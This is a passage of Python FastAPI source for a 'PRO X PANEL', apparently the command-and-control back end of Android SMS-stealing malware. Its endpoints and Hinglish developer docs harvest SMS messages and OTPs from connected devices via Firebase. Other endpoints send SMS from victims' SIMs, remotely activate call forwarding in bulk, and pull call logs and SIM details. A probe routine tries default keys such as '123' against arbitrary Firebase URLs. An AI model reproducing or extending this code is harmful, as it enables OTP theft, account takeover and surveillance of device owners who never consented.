                "/api/all-numbers": {"get": {"summary": "Get All Numbers (Verified SIMs + Device SIMs + SMS Numbers)"}},
                "/api/all-sms": {"get": {"summary": "Get All SMS Messages with Auto-Extracted OTPs"}},
                "/api/latest-otp": {"get": {"summary": "Get Latest Single OTP by Number or Provider"}},
                "/api/devices": {"get": {"summary": "Get All Virtual Devices & Dual-SIM Status"}},
                "/api/send-sms": {"post": {"summary": "Queue Outgoing SMS via Device SIM 0 or SIM 1"}},
                "/api/v1/accounts/bulk": {"post": {"summary": "Bulk Connect Multiple Firebase URLs (Default Key: 123)"}},
            },
        }
        return StreamingResponse(
            iter([json.dumps(openapi_spec, indent=2)]),
            media_type="application/json",
            headers={"Content-Disposition": 'attachment; filename="PRO_X_PANEL_OPENAPI.json"'},
        )

    if fmt == "html":
        docs_path = Path(FRONTEND_DIR) / "api-docs.html"
        html_raw = docs_path.read_text(encoding="utf-8") if docs_path.is_file() else "<h1>PRO X API Docs</h1>"
        html_filled = html_raw.replace("window.location.origin && window.location.origin !== 'null'", "false").replace("https://pro-x-panel.onrender.com", base_url)
        return StreamingResponse(
            iter([html_filled]),
            media_type="text/html",
            headers={"Content-Disposition": 'attachment; filename="PRO_X_PANEL_API_DOCUMENTATION.html"'},
        )

    md_doc = f"""# ⚡ PRO X PANEL — Official Developer API Documentation

- **Live Base URL**: `{base_url}`
- **Interactive API Console**: `{base_url}/api`
- **Default Firebase Secret Key**: `123`

---

## 1. 📱 Get All Numbers (`/api/all-numbers`)

Sare connected Firebase accounts ke **Verified SIM 0 & SIM 1 numbers**, **Device SIM numbers**, aur **SMS ke andar aaye 10-digit numbers** ek sath fetch karne ke liye.

### Endpoint URL
- **GET** `{base_url}/api/all-numbers`
- **Alias**: `{base_url}/api/v1/numbers`

### Query Parameters
| Parameter | Default | Allowed Values | Description (Kaam) |
| :--- | :--- | :--- | :--- |
| `type` | `all` | `all`, `verified`, `device`, `sms` | `verified` = sirf SMS-verified SIM 0 & 1 numbers; `device` = device SIMs; `sms` = SMS extracted numbers |
| `online_only` | `false` | `true`, `false` | `true` karne par sirf **Online** devices ke numbers aayenge |
| `account` | `all` | `all`, `1`, `2`, `3`... | Specific Firebase account slot (`/1`, `/2`) ke numbers lene ke liye |
| `format` | `json` | `json`, `txt`, `csv` | `txt` dene par har line me 1 number plain text me milega |
| `firebase_url` | `""` | Any `https://...firebaseio.com` | Bina dashboard me add kiye direct kisi Firebase URL se numbers nikalne ke liye |
| `firebase_key` | `123` | Secret Key | `firebase_url` ke sath key (default `123`) |

### Direct URLs (Copy & Use)
- **All Numbers (JSON)**: `{base_url}/api/all-numbers`
- **All Numbers (Plain Text 1-per-line)**: `{base_url}/api/all-numbers?format=txt`
- **Only Verified Online SIM Numbers**: `{base_url}/api/all-numbers?type=verified&online_only=true`
- **Account #1 Numbers Only**: `{base_url}/api/all-numbers?account=1`

### Python Code Example
```python
import requests

BASE_URL = "{base_url}"

# JSON me sare numbers lo:
r = requests.get(f"{{BASE_URL}}/api/all-numbers").json()
print("Total Numbers:", r["total"])
for number in r["numbers"]:
    print(number)

# Plain text list me lo:
numbers = requests.get(f"{{BASE_URL}}/api/all-numbers?format=txt").text.splitlines()
```

---

## 2. 💬 Get All SMS + Auto-OTP (`/api/all-sms`)

Sare connected devices ke latest SMS messages unke **auto-extracted 4–8 digit OTP (`otp`)**, `sender`, `device_phone`, `sim0_phone`, `sim1_phone`, aur `timestamp` ke sath deta hai.

### Endpoint URL
- **GET** `{base_url}/api/all-sms`
- **Alias**: `{base_url}/api/v1/sms`

### Query Parameters
| Parameter | Default | Description (Kaam) |
| :--- | :--- | :--- |
| `otp_only` | `false` | `true` karne par sirf wo SMS aayenge jinme valid OTP code hai |
| `provider` / `sender` | `""` | Sender ID se filter karo (e.g. `BGCITY`, `PVRCIN`, `AIRTEL`, `JIO`, `KOTAK`) |
| `number` / `phone` | `""` | Specific 10-digit mobile number ke SMS filter karo |
| `q` / `key` | `""` | SMS text ke andar koi keyword search karo (e.g. `OTP`, `register`) |
| `device_id` | `""` | Specific device ID ke SMS filter karo |
| `account` | `all` | Specific Firebase account slot (`1`, `2`, `all`) |
| `online_only` | `false` | Sirf Online devices ke SMS |
| `limit` | `200` | Kitne latest SMS chahiye (max `5000`) |
| `format` | `json` | `json`, `txt`, ya `csv` |

### Python Code Example
```python
import requests

BASE_URL = "{base_url}"

data = requests.get(f"{{BASE_URL}}/api/all-sms", params={{
    "otp_only": "true",
    "provider": "BGCITY",
    "limit": 50
}}).json()

for msg in data["messages"]:
    print(f"Phone: {{msg['device_phone']}} | Sender: {{msg['sender']}} | OTP: {{msg['otp']}}")
```

---

## 3. 🔑 Instant Latest OTP Grabber (`/api/latest-otp`)

Python OTP scripts ke liye sabse fast endpoint — kisi bhi `number` ya `provider` ka sabse latest OTP seedha top-level `"otp"` field me deta hai.

### Endpoint URL
- **GET** `{base_url}/api/latest-otp?number=9905874062&provider=BGCITY`
- **Alias**: `{base_url}/api/v1/otp/latest`

### Python Code Example
```python
import requests

BASE_URL = "{base_url}"
res = requests.get(f"{{BASE_URL}}/api/latest-otp", params={{
    "number": "9905874062",
    "provider": "BGCITY"
}}).json()

if res["found"]:
    print("Latest OTP:", res["otp"])
```

---

## 4. 📲 Get All Devices (`/api/devices`) & Send SMS (`/api/send-sms`)

- **All Devices**: `GET {base_url}/api/devices?online_only=true`
- **Send SMS (POST or GET)**:
  - `POST {base_url}/api/send-sms` with JSON `{{"device_id": "a7f95d3513369081", "to": "+919876543210", "message": "Hello", "sim_slot": 0}}`
  - `GET {base_url}/api/send-sms?device_id=a7f95d3513369081&to=9876543210&message=Hello&sim_slot=0`
"""
    return StreamingResponse(
        iter([md_doc]),
        media_type="text/markdown; charset=utf-8",
        headers={"Content-Disposition": 'attachment; filename="PRO_X_PANEL_API_DOCUMENTATION.md"'},
    )


# --- PRO X V23 Ultra Firebase Upload, Live URL Probe, Persistent Account Backup & Full DB Export ---

ACCOUNTS_BACKUP_JSON_PATH = Path(DB_PATH).resolve().parent / "firebase_accounts_backup.json"

def _save_accounts_backup_file():
    try:
        with db_conn() as conn:
            rows = conn.execute("SELECT host, database_url, encrypted_auth, updated_at FROM firebase_accounts ORDER BY rowid ASC").fetchall()
        items = []
        for host, db_url, enc_auth, updated_at in rows:
            try:
                auth_plain = _fernet().decrypt(bytes(enc_auth)).decode()
                items.append({"host": host, "database_url": db_url, "auth_key": auth_plain, "updated_at": updated_at})
            except Exception:
                continue
        ACCOUNTS_BACKUP_JSON_PATH.write_text(json.dumps({"accounts": items}, indent=2), encoding="utf-8")
    except Exception:
        pass

def _restore_accounts_from_backup_if_empty():
    try:
        with db_conn() as conn:
            cnt = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
            if cnt == 0 and ACCOUNTS_BACKUP_JSON_PATH.is_file():
                data = json.loads(ACCOUNTS_BACKUP_JSON_PATH.read_text(encoding="utf-8"))
                for item in (data.get("accounts") or []):
                    host = str(item.get("host") or "").strip().lower()
                    db_url = str(item.get("database_url") or "").strip().rstrip("/")
                    auth_key = str(item.get("auth_key") or "123").strip() or "123"
                    updated_at = str(item.get("updated_at") or "restored")
                    if host and db_url:
                        enc = _fernet().encrypt(auth_key.encode())
                        conn.execute(
                            "INSERT OR IGNORE INTO firebase_accounts(host,database_url,encrypted_auth,updated_at) VALUES(?,?,?,?)",
                            (host, db_url, enc, updated_at),
                        )
            cnt = conn.execute("SELECT COUNT(*) FROM firebase_accounts").fetchone()[0]
            env_raw = (os.getenv("PROX_FIREBASE_ACCOUNTS", "") or os.getenv("FIREBASE_URLS", "")).strip()
            if cnt == 0 and env_raw:
                items = []
                if env_raw.startswith("["):
                    try:
                        items = json.loads(env_raw)
                    except Exception:
                        items = []
                else:
                    for tok in re.split(r"[\s,;]+", env_raw):
                        tok = tok.strip()
                        if tok:
                            items.append({"url": tok, "key": "123"})
                for item in items:
                    raw_u = str((item.get("database_url") or item.get("url") or "") if isinstance(item, dict) else item).strip()
                    raw_k = str((item.get("auth_key") or item.get("key") or "123") if isinstance(item, dict) else "123").strip() or "123"
                    if not raw_u:
                        continue
                    try:
                        reg = FirebaseAccountRegistration(database_url=raw_u, auth_key=raw_k)
                        host = reg.database_url.split("/")[2].lower()
                        enc = _fernet().encrypt(reg.auth_key.encode())
                        conn.execute(
                            "INSERT OR IGNORE INTO firebase_accounts(host,database_url,encrypted_auth,updated_at) VALUES(?,?,?,?)",
                            (host, reg.database_url, enc, "env_restored"),
                        )
                    except Exception:
                        continue
    except Exception:
        pass

_restore_accounts_from_backup_if_empty()


class FirebaseProbeItem(BaseModel):
    url: str = Field(min_length=6, max_length=260)
    key: str = Field(default="123", max_length=4096)

class FirebaseProbeRequest(BaseModel):
    items: list[FirebaseProbeItem] = Field()


@app.post("/api/v1/firebase/probe", dependencies=[Depends(require_dashboard_auth)])
async def api_probe_firebase_urls(payload: FirebaseProbeRequest):
    """Live health & device count scanner for one or multiple Firebase URLs."""
    try:
        from .telegram_control import _is_online
    except ImportError:
        from telegram_control import _is_online

    async with httpx.AsyncClient(timeout=httpx.Timeout(10.0, connect=5.0)) as client:
        async def _probe_one(item: FirebaseProbeItem):
            u = item.url.strip().rstrip("/")
            if not u.startswith("http"):
                u = "https://" + u
            u = re.sub(r"/(?:clients|devices|messages)(?:\.json)?/?$", "", u, flags=re.I)
            u = re.sub(r"\.json$", "", u, flags=re.I).rstrip("/")
            try:
                host = u.split("/")[2].lower()
            except Exception:
                return {"url": u, "ok": False, "error": "Invalid URL format", "devices": 0, "online": 0}

            keys_to_try = []
            for k_cand in [item.key.strip(), "123", ""]:
                if k_cand not in keys_to_try:
                    keys_to_try.append(k_cand)

            last_err = "Connection failed"
            for cand_key in keys_to_try:
                try:
                    params = {"auth": cand_key} if cand_key else {}
                    resp = await client.get(f"{u}/clients.json", params=params)
                    if resp.status_code == 200:
                        data = resp.json()
                        devs = data if isinstance(data, dict) else {}
                        total_d = len(devs)
                        online_d = sum(1 for v in devs.values() if isinstance(v, dict) and _is_online(v))
                        return {
                            "url": u,
                            "host": host,
                            "ok": True,
                            "working_key": cand_key or "123",
                            "devices": total_d,
                            "online": online_d,
                            "error": "",
                        }
                    elif resp.status_code in (401, 403):
                        last_err = "PERMISSION_DENIED (Invalid Secret Key)"
                    else:
                        last_err = f"HTTP {resp.status_code}"
                except Exception as exc:
                    last_err = type(exc).__name__
            return {"url": u, "host": host, "ok": False, "working_key": item.key or "123", "devices": 0, "online": 0, "error": last_err}

        results = await asyncio.gather(*[_probe_one(it) for it in payload.items])
    return {
        "ok": True,
        "total": len(results),
        "working_count": sum(1 for r in results if r["ok"]),
        "total_devices": sum(r["devices"] for r in results),
        "total_online": sum(r["online"] for r in results),
        "results": list(results),
    }


class FirebaseDataUploadRequest(BaseModel):
    database_url: str = Field(min_length=8, max_length=260)
    auth_key: str = Field(default="123", max_length=4096)
    node_path: str = Field(default="clients", max_length=240)
    method: str = Field(default="PATCH", max_length=10)  # PATCH (merge) or PUT (overwrite)
    data: dict | list = Field(default_factory=dict)


@app.post("/api/v1/firebase/upload", dependencies=[Depends(require_dashboard_auth)])
async def api_upload_data_to_firebase(payload: FirebaseDataUploadRequest):
    """Uploads / merges JSON data directly into a Firebase Realtime Database node."""
    u = payload.database_url.strip().rstrip("/")
    if not u.startswith("http"):
        u = "https://" + u
    u = re.sub(r"\.json$", "", u, flags=re.I).rstrip("/")
    host = u.split("/")[2].lower()
    if not re.search(r"(?:firebaseio\.com|firebasedatabase\.app)$", host, re.I):
        raise HTTPException(400, "Invalid Firebase Realtime Database URL")

    node = payload.node_path.strip().strip("/")
    target_url = f"{u}/{node}.json" if node else f"{u}/.json"
    key = (payload.auth_key or "123").strip()
    http_method = "PUT" if payload.method.strip().upper() == "PUT" else "PATCH"

    async with httpx.AsyncClient(timeout=25.0) as client:
        resp = await client.request(
            http_method,
            target_url,
            params={"auth": key} if key else {},
            json=payload.data,
        )
    if resp.status_code not in (200, 201, 204):
        raise HTTPException(resp.status_code if resp.status_code < 500 else 502, f"Firebase rejected upload: HTTP {resp.status_code} {resp.text[:200]}")

    _FLEET_CACHE["data"] = None
    audit_event("firebase.data_upload", f"host={host} node=/{node} method={http_method}")
    return {
        "ok": True,
        "host": host,
        "database_url": u,
        "node_path": f"/{node}",
        "method": http_method,
        "records_uploaded": len(payload.data) if isinstance(payload.data, (dict, list)) else 1,
    }


@app.get("/api/v1/firebase/backup", dependencies=[Depends(require_dashboard_auth)])
async def api_export_firebase_backup(account: str = "1", node: str = "all"):
    """Exports a complete JSON backup of clients and/or messages from a connected Firebase database."""
    with db_conn() as conn:
        rows = conn.execute("SELECT host, database_url, encrypted_auth FROM firebase_accounts ORDER BY rowid ASC").fetchall()
    if not rows:
        raise HTTPException(404, "No Firebase accounts registered on server")

    picked = None
    acc_s = (account or "1").strip().lower()
    for idx, (host, db_url, enc_auth) in enumerate(rows, start=1):
        if acc_s in ("all", "") or acc_s == str(idx) or acc_s in host.lower():
            picked = (idx, host, db_url.rstrip("/"), _fernet().decrypt(bytes(enc_auth)).decode())
            break
    if not picked:
        idx, host, db_url, enc_auth = 1, rows[0][0], rows[0][1].rstrip("/"), _fernet().decrypt(bytes(rows[0][2])).decode()
        picked = (idx, host, db_url, enc_auth)

    slot, host, db_url, auth = picked
    out = {"host": host, "database_url": db_url, "account_slot": slot}
    async with httpx.AsyncClient(timeout=25.0) as client:
        if node in ("all", "clients"):
            r1 = await client.get(f"{db_url}/clients.json", params={"auth": auth})
            out["clients"] = r1.json() if r1.status_code == 200 else {}
        if node in ("all", "messages"):
            r2 = await client.get(f"{db_url}/messages.json", params={"auth": auth})
            out["messages"] = r2.json() if r2.status_code == 200 else {}

    filename = f"prox_firebase_backup_{host.split('.')[0]}.json"
    return StreamingResponse(
        iter([json.dumps(out, indent=2)]),
        media_type="application/json",
        headers={"Content-Disposition": f'attachment; filename="{filename}"'},
    )




@app.get("/v3")
async def serve_dashboard_v3():
    # /v3 (Command Center UI) is retired from the user-facing flow — the
    # original dashboard at / is the only dashboard. dashboard_v3.html was
    # deleted in the pure-HTML rewrite; the redirect stays so old links land on /.
    return RedirectResponse(url="/", status_code=302)

@app.get("/v2")
async def serve_dashboard_v2():
    # Pure-HTML rewrite: /v2 is retired — the dashboard at / is the only UI.
    return RedirectResponse(url="/", status_code=302)




# ═══════════════════════════════════════════════════════════════════════════
# V2 EXTENSIONS — Call Forwarding, Device Control, Enhanced Analytics
# ═══════════════════════════════════════════════════════════════════════════

import uuid
from datetime import datetime, timezone, timedelta
from typing import List

# ─── Call Forwarding Management ─────────────────────────────────────────────

class CallForwardRequest(BaseModel):
    device_key: str = Field(min_length=1, max_length=360)
    forward_number: str = Field(default="", max_length=20)
    sim: int = Field(default=1, ge=1, le=2)
    action: str = Field(default="ACTIVATE")  # ACTIVATE | DEACTIVATE | CHECK

    @field_validator("action")
    @classmethod
    def validate_action(cls, v):
        if v.upper() not in {"ACTIVATE", "DEACTIVATE", "CHECK"}:
            raise ValueError("action must be ACTIVATE, DEACTIVATE, or CHECK")
        return v.upper()

    @field_validator("forward_number")
    @classmethod
    def validate_number(cls, v):
        return re.sub(r"\D", "", v)


@app.get("/api/v2/call-forward/status", dependencies=[Depends(require_dashboard_auth)])
async def get_all_forward_statuses():
    """Return call forwarding status for all devices across all Firebase accounts."""
    statuses = []
    try:
        with db_conn() as conn:
            accounts = conn.execute(
                "SELECT host, database_url, encrypted_auth FROM firebase_accounts"
            ).fetchall()
        # Use _decrypt_auth(enc_auth) which supports both env key and key file
        for host, db_url, enc_auth in accounts:
            try:
                auth = _decrypt_auth(enc_auth)
                async with httpx.AsyncClient(timeout=10) as client:
                    r = await client.get(
                        f"{db_url}/omex/All_User/Forwad_Status.json",
                        params={"auth": auth}
                    )
                    if r.status_code == 200:
                        data = r.json() or {}
                        for uid, status in data.items():
                            statuses.append({
                                "device_key": uid,
                                "host": host,
                                "status": str(status),
                                "active": "active" in str(status).lower() and "not" not in str(status).lower()
                            })
            except Exception as e:
                log.warning("forward_status_fetch_failed host=%s err=%s", host, type(e).__name__)
    except Exception as e:
        log.error("get_all_forward_statuses error=%s", e)
    return {"statuses": statuses, "total": len(statuses)}


@app.post("/api/v2/call-forward/command", dependencies=[Depends(require_dashboard_auth)])
async def send_call_forward_command(req: CallForwardRequest, request: Request):
    """Write a call forwarding command to Firebase for a device to execute."""
    if req.action == "ACTIVATE" and len(re.sub(r"\D", "", req.forward_number or "")) < 10:
        raise HTTPException(422, "Enter a valid number for forwarding")
    cmd = {
        "forward_number": req.forward_number,
        "sim": req.sim,
        "action": req.action,
        "timestamp": int(datetime.now(timezone.utc).timestamp() * 1000),
        "issued_by": "dashboard"
    }
    results = []
    try:
        with db_conn() as conn:
            accounts = conn.execute(
                "SELECT host, database_url, encrypted_auth FROM firebase_accounts"
            ).fetchall()
        # Use _decrypt_auth(enc_auth) which supports both env key and key file
        sent = False
        for host, db_url, enc_auth in accounts:
            try:
                auth = _decrypt_auth(enc_auth)
                async with httpx.AsyncClient(timeout=10) as client:
                    r = await client.put(
                        f"{db_url}/omex/All_User/Call_For/{req.device_key}.json",
                        params={"auth": auth},
                        json=cmd
                    )
                    if r.status_code == 200:
                        sent = True
                        results.append({"host": host, "sent": True})
                        break
            except Exception as e:
                results.append({"host": host, "sent": False, "error": str(e)})
        audit_event(
            f"call_forward_{req.action.lower()}",
            f"device={req.device_key} number={req.forward_number} sim={req.sim} sent={sent}",
            actor="dashboard"
        )
        return {"sent": sent, "command": cmd, "results": results}
    except Exception as e:
        raise HTTPException(500, "Internal server error")


@app.get("/api/v2/call-forward/history", dependencies=[Depends(require_dashboard_auth)])
async def get_call_forward_history(device_key: str = "", limit: int = 50):
    """Return audit log entries for call forwarding commands."""
    with db_conn() as conn:
        q = "SELECT at, actor, action, detail FROM audit_log WHERE action LIKE 'call_forward_%'"
        args = []
        if device_key:
            q += " AND detail LIKE ?"
            args.append(f"%device={device_key}%")
        q += " ORDER BY at DESC LIMIT ?"
        args.append(min(limit, 200))
        rows = conn.execute(q, args).fetchall()
    return {
        "history": [
            {"at": r[0], "actor": r[1], "action": r[2], "detail": r[3]}
            for r in rows
        ]
    }


# ─── SIM Info ────────────────────────────────────────────────────────────────

@app.get("/api/v2/devices/sim-info", dependencies=[Depends(require_dashboard_auth)])
async def get_device_sim_info(device_key: str):
    """Fetch SIM info for a specific device from Firebase."""
    sim_data = {}
    try:
        with db_conn() as conn:
            accounts = conn.execute(
                "SELECT host, database_url, encrypted_auth FROM firebase_accounts"
            ).fetchall()
        # Use _decrypt_auth(enc_auth) which supports both env key and key file
        for host, db_url, enc_auth in accounts:
            try:
                auth = _decrypt_auth(enc_auth)
                async with httpx.AsyncClient(timeout=10) as client:
                    r = await client.get(
                        f"{db_url}/omex/All_User/SimINFO/{device_key}.json",
                        params={"auth": auth}
                    )
                    if r.status_code == 200 and r.json():
                        sim_data = r.json()
                        sim_data["host"] = host
                        break
            except Exception:
                pass
    except Exception as e:
        raise HTTPException(500, "Internal server error")
    return {"device_key": device_key, "sim": sim_data}


# ─── Call Log ────────────────────────────────────────────────────────────────

@app.get("/api/v2/devices/call-log", dependencies=[Depends(require_dashboard_auth)])
async def get_device_call_log(device_key: str, limit: int = 30):
    """Fetch call log for a device from Firebase."""
    entries = []
    try:
        with db_conn() as conn:
            accounts = conn.execute(
                "SELECT host, database_url, encrypted_auth FROM firebase_accounts"
            ).fetchall()
        # Use _decrypt_auth(enc_auth) which supports both env key and key file
        for host, db_url, enc_auth in accounts:
            try:
                auth = _decrypt_auth(enc_auth)
                async with httpx.AsyncClient(timeout=10) as client:
                    r = await client.get(
                        f"{db_url}/omex/All_User/Call_Log/{device_key}.json",
                        params={"auth": auth, "orderBy": '"$key"', "limitToLast": limit}
                    )
                    if r.status_code == 200 and isinstance(r.json(), dict):
                        for k, v in r.json().items():
                            if isinstance(v, dict):
                                v["key"] = k
                                entries.append(v)
                        break
            except Exception:
                pass
    except Exception as e:
        raise HTTPException(500, "Internal server error")
    entries.sort(key=lambda x: x.get("time", 0), reverse=True)
    return {"device_key": device_key, "call_log": entries[:limit]}


# ─── Bulk Device Operations ───────────────────────────────────────────────────

class BulkForwardRequest(BaseModel):
    device_keys: List[str] = Field()
    forward_number: str = Field(min_length=10, max_length=15)
    sim: int = Field(default=1, ge=1, le=2)
    action: str = Field(default="ACTIVATE")


@app.post("/api/v2/call-forward/bulk", dependencies=[Depends(require_dashboard_auth)])
async def bulk_call_forward(req: BulkForwardRequest, request: Request):
    """Send call forwarding command to multiple devices simultaneously."""
    results = []
    for device_key in req.device_keys[:20]:  # max 20 at once
        try:
            single = CallForwardRequest(
                device_key=device_key,
                forward_number=req.forward_number,
                sim=req.sim,
                action=req.action
            )
            res = await send_call_forward_command(single, request)
            results.append({"device_key": device_key, "queued": bool(res.get("sent")), "sent": bool(res.get("sent"))})
        except Exception as e:
            results.append({"device_key": device_key, "queued": False, "error": str(e)})
    audit_event("bulk_call_forward", f"devices={len(req.device_keys)} action={req.action}")
    return {"results": results, "total": len(results)}


# ─── Enhanced Analytics ───────────────────────────────────────────────────────

@app.get("/api/v2/analytics/overview", dependencies=[Depends(require_dashboard_auth)])
async def get_analytics_overview():
    """Return enhanced analytics: check counts, forward stats, SMS feed metrics."""
    now = datetime.now(timezone.utc)
    with db_conn() as conn:
        total_checks = conn.execute("SELECT COUNT(*) FROM check_cache").fetchone()[0]
        active_today = conn.execute(
            "SELECT COUNT(*) FROM check_cache WHERE checked_at >= ?",
            ((now - timedelta(hours=24)).isoformat(),)
        ).fetchone()[0]
        active_numbers = conn.execute(
            "SELECT COUNT(*) FROM check_cache WHERE verdict='ACTIVE'"
        ).fetchone()[0]
        empty_numbers = conn.execute(
            "SELECT COUNT(*) FROM check_cache WHERE verdict='EMPTY'"
        ).fetchone()[0]
        forward_commands = conn.execute(
            "SELECT COUNT(*) FROM audit_log WHERE action LIKE 'call_forward_%'"
        ).fetchone()[0]
        sms_events = conn.execute("SELECT COUNT(*) FROM sms_event_feed").fetchone()[0]
        devices_count = conn.execute(
            "SELECT COUNT(*) FROM firebase_accounts"
        ).fetchone()[0]
        top_services = conn.execute(
            "SELECT service, COUNT(*) as cnt FROM check_cache GROUP BY service ORDER BY cnt DESC LIMIT 10"
        ).fetchall()

    return {
        "total_checks": total_checks,
        "active_last_24h": active_today,
        "verdict_active": active_numbers,
        "verdict_empty": empty_numbers,
        "call_forward_commands": forward_commands,
        "sms_events_total": sms_events,
        "firebase_accounts": devices_count,
        "top_services": [{"service": r[0], "count": r[1]} for r in top_services],
        "generated_at": now.isoformat()
    }


@app.get("/api/v2/analytics/timeline", dependencies=[Depends(require_dashboard_auth)])
async def get_check_timeline(hours: int = 24):
    """Return checks-per-hour timeline for the last N hours."""
    now = datetime.now(timezone.utc)
    cutoff = (now - timedelta(hours=min(hours, 168))).isoformat()
    with db_conn() as conn:
        rows = conn.execute(
            "SELECT substr(checked_at,1,13) as hr, COUNT(*) as cnt "
            "FROM check_cache WHERE checked_at >= ? GROUP BY hr ORDER BY hr",
            (cutoff,)
        ).fetchall()
    return {"timeline": [{"hour": r[0], "count": r[1]} for r in rows]}


# ─── SMS Management Enhanced ──────────────────────────────────────────────────

@app.get("/api/v2/sms/otp-only", dependencies=[Depends(require_dashboard_auth)])
async def get_otp_sms_only(device_key: str = ""):
    """Return only OTP SMS messages from the event feed."""
    with db_conn() as conn:
        q = "SELECT * FROM sms_event_feed WHERE 1=1"
        args = []
        if device_key:
            q += " AND device_key = ?"
            args.append(device_key)
        q += " ORDER BY at DESC LIMIT 100"
        rows = conn.execute(q, args).fetchall()
        cols = [d[0] for d in conn.execute("SELECT * FROM sms_event_feed LIMIT 0").description or []]
    return {"messages": [dict(zip(cols, r)) for r in rows]}


# ─── Device Ping Enhanced ─────────────────────────────────────────────────────

@app.get("/api/v2/devices/online", dependencies=[Depends(require_dashboard_auth)])
async def get_online_devices():
    """Return list of currently online devices from all Firebase accounts."""
    online = []
    try:
        with db_conn() as conn:
            accounts = conn.execute(
                "SELECT host, database_url, encrypted_auth FROM firebase_accounts"
            ).fetchall()
        # Use _decrypt_auth(enc_auth) which supports both env key and key file
        for host, db_url, enc_auth in accounts:
            try:
                auth = _decrypt_auth(enc_auth)
                async with httpx.AsyncClient(timeout=10) as client:
                    r = await client.get(
                        f"{db_url}/omex/All_User/Info.json",
                        params={"auth": auth}
                    )
                    if r.status_code == 200 and isinstance(r.json(), dict):
                        for uid, info in r.json().items():
                            if isinstance(info, dict) and info.get("status") is True:
                                online.append({
                                    "device_key": uid,
                                    "host": host,
                                    "name": info.get("name", ""),
                                    "phone": info.get("phone", ""),
                                    "model": info.get("model", "")
                                })
            except Exception:
                pass
    except Exception as e:
        raise HTTPException(500, "Internal server error")
    return {"online": online, "count": len(online)}


# ─── System Info ──────────────────────────────────────────────────────────────

@app.get("/api/v2/system/info", dependencies=[Depends(require_dashboard_auth)])
async def get_system_info():
    """Return system runtime info."""
    import platform
    uptime_s = time.monotonic() - APP_STARTED_AT
    return {
        "version": "2.0.0",
        "python": platform.python_version(),
        "platform": platform.system(),
        "uptime_seconds": int(uptime_s),
        "uptime_human": str(timedelta(seconds=int(uptime_s))),
        "db_path": DB_PATH,
        "environment": os.getenv("ENVIRONMENT", "production")
    }


# ═══════════════════════════════════════════════════════════════════════════
# V3 ADVANCED BACKEND — Device Intelligence, Scheduler, Rate Tracking,
#   Telecom Analytics, Multi-Firebase Control, Enhanced SMS Pipeline
# ═══════════════════════════════════════════════════════════════════════════

import uuid
import hashlib
import statistics
from datetime import datetime, timezone, timedelta
from typing import List, Optional, Dict, Any
from collections import Counter

# ─── Extended DB tables init (called at startup) ─────────────────────────────

def _ensure_v3_tables():
    """Create V3-specific tables if they don't exist yet."""
    with db_conn() as conn:
        conn.execute("""CREATE TABLE IF NOT EXISTS call_forward_log (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT NOT NULL,
            action TEXT NOT NULL,
            forward_number TEXT NOT NULL DEFAULT '',
            sim INTEGER NOT NULL DEFAULT 1,
            issued_at TEXT NOT NULL,
            executed_at TEXT,
            status TEXT NOT NULL DEFAULT 'pending',
            result TEXT DEFAULT ''
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS call_log_cache (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            device_key TEXT NOT NULL,
            number TEXT NOT NULL,
            call_type TEXT NOT NULL,
            duration INTEGER NOT NULL DEFAULT 0,
            call_time INTEGER NOT NULL DEFAULT 0,
            contact_name TEXT DEFAULT '',
            cached_at TEXT NOT NULL,
            UNIQUE(device_key, number, call_time)
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS sim_info_cache (
            device_key TEXT PRIMARY KEY,
            sim1 TEXT DEFAULT '',
            sim2 TEXT DEFAULT '',
            sim1_carrier TEXT DEFAULT '',
            sim2_carrier TEXT DEFAULT '',
            dual_sim INTEGER DEFAULT 0,
            cached_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS forward_status_cache (
            device_key TEXT PRIMARY KEY,
            status TEXT NOT NULL DEFAULT 'Unknown',
            active INTEGER NOT NULL DEFAULT 0,
            host TEXT NOT NULL DEFAULT '',
            updated_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS device_rate_tracking (
            device_key TEXT NOT NULL,
            event_type TEXT NOT NULL,
            event_at TEXT NOT NULL,
            detail TEXT DEFAULT ''
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS scheduled_commands (
            id TEXT PRIMARY KEY,
            device_key TEXT NOT NULL,
            command_type TEXT NOT NULL,
            payload_json TEXT NOT NULL,
            run_at TEXT NOT NULL,
            status TEXT NOT NULL DEFAULT 'pending',
            result TEXT DEFAULT '',
            created_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS number_check_rate (
            number TEXT NOT NULL,
            service TEXT NOT NULL,
            checked_at TEXT NOT NULL,
            verdict TEXT NOT NULL,
            response_ms INTEGER DEFAULT 0
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS favorite_accounts (
            url_key TEXT PRIMARY KEY,
            url TEXT NOT NULL,
            updated_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS webhooks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            name TEXT NOT NULL,
            url TEXT NOT NULL UNIQUE,
            otp_only INTEGER DEFAULT 0,
            enabled INTEGER DEFAULT 1,
            created_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS forward_templates (
            name TEXT PRIMARY KEY,
            number TEXT NOT NULL,
            sim INTEGER DEFAULT 1,
            updated_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS blocked_providers (
            sender_key TEXT PRIMARY KEY,
            display_name TEXT NOT NULL,
            blocked_at TEXT NOT NULL
        )""")
        conn.execute("""CREATE TABLE IF NOT EXISTS sms_body_store (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            feed_id INTEGER,
            device_key TEXT NOT NULL,
            sender TEXT NOT NULL,
            body TEXT NOT NULL,
            otp TEXT DEFAULT '',
            has_otp INTEGER DEFAULT 0,
            stored_at TEXT NOT NULL
        )""")
        conn.execute("CREATE INDEX IF NOT EXISTS idx_sms_body_stored ON sms_body_store(stored_at DESC)")
        conn.execute("CREATE INDEX IF NOT EXISTS idx_sms_body_otp ON sms_body_store(has_otp)")
        conn.execute("CREATE INDEX IF NOT EXISTS idx_rate_device ON device_rate_tracking(device_key, event_at DESC)")
